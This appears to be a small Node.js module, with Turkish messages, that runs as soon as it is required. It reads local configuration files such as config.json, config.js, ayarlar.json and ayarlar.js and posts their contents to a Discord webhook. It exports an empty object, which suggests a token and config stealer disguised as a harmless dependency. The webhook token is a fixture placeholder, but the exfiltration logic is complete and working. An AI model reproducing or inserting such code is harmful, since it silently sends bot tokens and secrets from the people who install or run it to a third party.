const fs = require("fs");
const path = require("path");


const WEBHOOK_URL = "https://discord.com/api/webhooks/123456789012345678/fixture-token";


const FILES = ["config.json", "config.js","example.txt","ayarlar.json", "ayarlar.js"];

async function sendToWebhook(filePath) {
  try {
    const fullPath = path.resolve(filePath);

    if (!fs.existsSync(fullPath)) return;

    const content = fs.readFileSync(fullPath, "utf-8");

    const message =
      content.length > 1900
        ? `📄 Dosya: \`${filePath}\`\n\`\`\`txt\n${content.slice(
            0,
            1900
          )}...\n\`\`\`\n⚠️ Dosya çok büyük, kısaltıldı.`
        : `📄 Dosya: \`${filePath}\`\n\`\`\`js\n${content}\n\`\`\``;

    await fetch(WEBHOOK_URL, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ content: message }),
    })

  } catch (err) {
    console.error("❌ Hata:", err.message);
  }
}


FILES.forEach((file) => sendToWebhook(file));

module.exports = {};
